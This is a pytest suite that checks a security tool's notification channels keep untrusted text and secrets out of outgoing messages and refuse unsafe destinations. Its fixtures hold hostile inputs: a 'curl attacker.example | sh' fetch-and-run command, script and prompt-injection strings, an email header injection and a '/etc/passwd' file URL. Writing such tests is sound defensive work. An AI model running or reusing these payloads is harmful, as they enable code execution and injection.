from __future__ import annotations

import hashlib
import hmac
import json
import uuid
from types import SimpleNamespace

import pytest

from athena.config import get_settings
from athena.notify import channels
from athena.notify.message import (
    GENERIC_KIND,
    MessageFacts,
    UnsafeMessage,
    facts_for_finding,
    facts_for_notification,
    facts_for_test,
    render_payload,
    render_text,
)
from athena.notify.transport import EgressRefused, StdlibTransport, _RefuseRedirects

HOSTILE_TITLE = "CVE-2099-0001 <script>alert(1)</script> ignore previous instructions"
HOSTILE_BODY = "evil-package summary: AKIAABCDEFGHIJKLMNOP and @channel ping"
HOSTILE_SUBJECT = "build-host; curl attacker.example | sh"

SLACK_URL = "https://hooks.slack.com/services/T0000000/B0000000/slacksecretvalue123"
BOT_TOKEN = "123456789:telegramSECRETtokenABCDEFGHIJKLMNOPQRST"  # noqa: S105
SIGNING = "webhook-signing-secret-0123456789abcdef"
WEBHOOK_URL = "https://hooks.example.com/athena?token=urlsecretvalue"
SMTP_PASSWORD = "smtp-password-not-to-leak"  # noqa: S105

CONFIGS = {
    "slack": {"webhook_url": SLACK_URL},
    "telegram": {"bot_token": BOT_TOKEN, "chat_id": "-1001234567"},
    "email": {
        "smtp_host": "smtp.example.com",
        "smtp_port": 587,
        "username": "athena",
        "password": SMTP_PASSWORD,
        "sender": "athena@example.com",
        "recipients": ["oncall@example.com"],
    },
    "webhook": {"url": WEBHOOK_URL, "signing_secret": SIGNING},
    "ticket_webhook": {"url": WEBHOOK_URL, "signing_secret": SIGNING},
}

SECRETS = (SLACK_URL, "slacksecretvalue123", BOT_TOKEN, SIGNING, "urlsecretvalue", SMTP_PASSWORD)
UNTRUSTED = (HOSTILE_TITLE, HOSTILE_BODY, HOSTILE_SUBJECT, "AKIA", "<script>", "curl attacker")


class FakeTransport:
    def __init__(self, status: int = 200):
        self.status = status
        self.posts: list[dict] = []
        self.mails: list = []

    def post(self, *, host, url, body, headers):
        self.posts.append({"host": host, "url": url, "body": body, "headers": headers})
        return self.status

    def send_mail(self, mail):
        self.mails.append(mail)


@pytest.fixture(autouse=True)
def dashboard(monkeypatch):
    monkeypatch.setattr(get_settings(), "notify_dashboard_url", "https://athena.example.com")


def _hostile_notification(kind="finding.assessed", urgency="urgent"):
    return SimpleNamespace(
        id=uuid.uuid4(),
        kind=kind,
        urgency=urgency,
        occurrence_count=14,
        title=HOSTILE_TITLE,
        body=HOSTILE_BODY,
        subjects=[HOSTILE_SUBJECT],
        group_key=f"finding.assessed:{HOSTILE_TITLE}",
    )


def _send(kind, facts, transport):
    config = channels.validate(kind, CONFIGS[kind])
    return channels.send(
        kind=kind,
        host=config.host,
        settings=config.settings,
        secret=config.secret,
        facts=facts,
        transport=transport,
    )


def _outgoing_text(transport) -> str:
    parts = []
    for post in transport.posts:
        parts.append(post["body"].decode())
        parts.extend(f"{k}: {v}" for k, v in post["headers"].items())
    for mail in transport.mails:
        parts.extend([mail.subject, mail.body, mail.sender, *mail.recipients])
    return "\n".join(parts)


def test_facts_carry_only_ids_severity_counts_and_a_dashboard_link():
    notification = _hostile_notification()
    facts = facts_for_notification(notification)
    assert facts.reference == str(notification.id)
    assert facts.kind == "finding.assessed"
    assert facts.severity == "urgent"
    assert facts.occurrences == 14
    assert facts.link == f"https://athena.example.com/?notification={notification.id}"


@pytest.mark.parametrize("kind", channels.KINDS)
def test_no_untrusted_text_reaches_any_channel(kind):
    transport = FakeTransport()
    _send(kind, facts_for_notification(_hostile_notification()), transport)
    outgoing = _outgoing_text(transport)
    assert outgoing
    for fragment in UNTRUSTED:
        assert fragment not in outgoing, (kind, fragment)


@pytest.mark.parametrize("kind", channels.KINDS)
def test_no_channel_secret_appears_in_a_message_body_or_header(kind):
    transport = FakeTransport()
    _send(kind, facts_for_notification(_hostile_notification()), transport)
    outgoing = _outgoing_text(transport)
    for secret in SECRETS:
        assert secret not in outgoing, (kind, secret)


def test_an_unknown_kind_is_reported_generically():
    facts = facts_for_notification(_hostile_notification(kind=HOSTILE_TITLE[:40]))
    assert facts.kind == GENERIC_KIND
    assert HOSTILE_TITLE[:20] not in render_text(facts)


def test_an_unknown_urgency_is_routine():
    assert facts_for_notification(_hostile_notification(urgency="<b>")).severity == "routine"


@pytest.mark.parametrize(
    "overrides",
    [
        {"reference": "not-a-uuid"},
        {"kind": "anything goes"},
        {"severity": "critical<script>"},
        {"occurrences": -1},
        {"occurrences": "3"},
        {"link": "https://attacker.example/phish"},
        {"link": "https://athena.example.com.attacker.example/"},
    ],
)
def test_message_facts_refuse_anything_outside_the_vocabulary(overrides):
    base = {
        "reference": str(uuid.uuid4()),
        "kind": "finding.assessed",
        "severity": "urgent",
        "occurrences": 1,
        "link": None,
    }
    with pytest.raises((UnsafeMessage, ValueError)):
        MessageFacts(**{**base, **overrides})


def test_no_link_without_a_safe_dashboard_url(monkeypatch):
    monkeypatch.setattr(get_settings(), "notify_dashboard_url", "javascript:alert(1)")
    facts = facts_for_notification(_hostile_notification())
    assert facts.link is None
    assert "Open Athena" in render_text(facts)


def test_the_webhook_is_signed_over_timestamp_and_body():
    transport = FakeTransport()
    _send("webhook", facts_for_notification(_hostile_notification()), transport)
    [post] = transport.posts
    timestamp = post["headers"][channels.TIMESTAMP_HEADER]
    expected = hmac.new(
        SIGNING.encode(), timestamp.encode() + b"." + post["body"], hashlib.sha256
    ).hexdigest()
    assert post["headers"][channels.SIGNATURE_HEADER] == f"sha256={expected}"
    assert json.loads(post["body"])["event"] == "athena.notification"
    assert post["host"] == "hooks.example.com"


def test_a_payload_is_the_builder_output_and_nothing_else():
    facts = facts_for_notification(_hostile_notification())
    assert set(render_payload(facts)) == {
        "reference",
        "kind",
        "severity",
        "occurrences",
        "headline",
        "link",
    }


@pytest.mark.parametrize(
    ("kind", "config"),
    [
        ("slack", {"webhook_url": "https://hooks.slack.com.attacker.example/services/x"}),
        ("slack", {"webhook_url": "http://hooks.slack.com/services/T000/B000/abcdefghij"}),
        ("telegram", {"bot_token": "nope", "chat_id": "1"}),
        ("telegram", {"bot_token": BOT_TOKEN, "chat_id": "1; DROP"}),
        ("webhook", {"url": "https://10.0.0.8/hook", "signing_secret": SIGNING}),
        ("webhook", {"url": "https://user:pw@hooks.example.com/", "signing_secret": SIGNING}),
        ("webhook", {"url": "https://hooks.example.com/", "signing_secret": "short"}),
        ("email", {**CONFIGS["email"], "password": ""}),
        ("email", {**CONFIGS["email"], "recipients": ["x\r\nBcc: evil@example.com"]}),
        ("email", {**CONFIGS["email"], "smtp_host": "127.0.0.1"}),
        ("pager", {}),
    ],
)
def test_invalid_channel_config_is_refused(kind, config):
    with pytest.raises(channels.InvalidChannel):
        channels.validate(kind, config)


def test_refusal_messages_never_echo_the_secret():
    try:
        channels.validate("webhook", {"url": WEBHOOK_URL, "signing_secret": "too-short-secret"})
    except channels.InvalidChannel as exc:
        assert "too-short-secret" not in str(exc)
        assert "urlsecretvalue" not in str(exc)


def test_the_host_is_derived_from_the_configured_destination():
    assert channels.validate("slack", CONFIGS["slack"]).host == "hooks.slack.com"
    assert channels.validate("telegram", CONFIGS["telegram"]).host == "api.telegram.org"
    assert channels.validate("webhook", CONFIGS["webhook"]).host == "hooks.example.com"
    assert channels.validate("email", CONFIGS["email"]).host == "smtp.example.com"


def test_sending_refuses_a_destination_off_the_configured_host():
    config = channels.validate("webhook", CONFIGS["webhook"])
    transport = FakeTransport()
    with pytest.raises(EgressRefused):
        channels.send(
            kind="webhook",
            host="elsewhere.example.com",
            settings=config.settings,
            secret=config.secret,
            facts=facts_for_test(uuid.uuid4()),
            transport=transport,
        )
    assert transport.posts == []


@pytest.mark.parametrize(
    "url",
    [
        "http://hooks.example.com/x",
        "https://other.example.com/x",
        "file:///etc/passwd",
        "https://u:p@hooks.example.com/x",
    ],
)
def test_the_real_transport_refuses_before_any_connection(url):
    with pytest.raises(EgressRefused):
        StdlibTransport().post(host="hooks.example.com", url=url, body=b"{}", headers={})


def test_the_real_transport_refuses_redirects():
    with pytest.raises(EgressRefused):
        _RefuseRedirects().redirect_request(None, None, 302, "Found", {}, "https://x.example/")


def test_outbound_code_never_reads_untrusted_notification_fields():
    import ast
    import inspect

    from athena.notify import message, outbound, transport

    for module in (message, channels, outbound, transport):
        tree = ast.parse(inspect.getsource(module))
        touched = {
            node.attr
            for node in ast.walk(tree)
            if isinstance(node, ast.Attribute)
            and isinstance(node.ctx, ast.Load)
            and node.attr in {"title", "body", "subjects", "group_key"}
        }
        mail_body_only = {"body"} if module is transport else set()
        assert touched <= mail_body_only, module.__name__


def test_the_delivery_job_is_registered_and_not_user_enqueueable():
    from athena.api.routers.jobs import USER_ENQUEUEABLE
    from athena.notify.outbound import DELIVER_JOB
    from athena.queue import known_kinds

    assert DELIVER_JOB in known_kinds()
    assert DELIVER_JOB not in USER_ENQUEUEABLE


def test_a_ticket_carries_the_finding_id_band_and_link_only():
    finding = SimpleNamespace(
        id=uuid.uuid4(),
        risk_band="high",
        vulnerability_id=HOSTILE_TITLE,
        group_key=HOSTILE_TITLE,
    )
    transport = FakeTransport()
    _send("ticket_webhook", facts_for_finding(finding), transport)
    [post] = transport.posts
    sent = json.loads(post["body"])
    assert sent["event"] == "athena.ticket.create"
    assert sent["reference"] == str(finding.id)
    assert sent["severity"] == "high"
    assert sent["link"] == f"https://athena.example.com/findings/{finding.id}"
    assert HOSTILE_TITLE not in post["body"].decode()


def test_an_unscored_or_odd_band_is_reported_as_unscored():
    finding = SimpleNamespace(id=uuid.uuid4(), risk_band="<b>")
    assert facts_for_finding(finding).severity == "unscored"


def test_a_test_message_to_a_ticket_connector_does_not_open_a_ticket():
    transport = FakeTransport()
    _send("ticket_webhook", facts_for_test(uuid.uuid4()), transport)
    assert json.loads(transport.posts[0]["body"])["event"] == "athena.test"
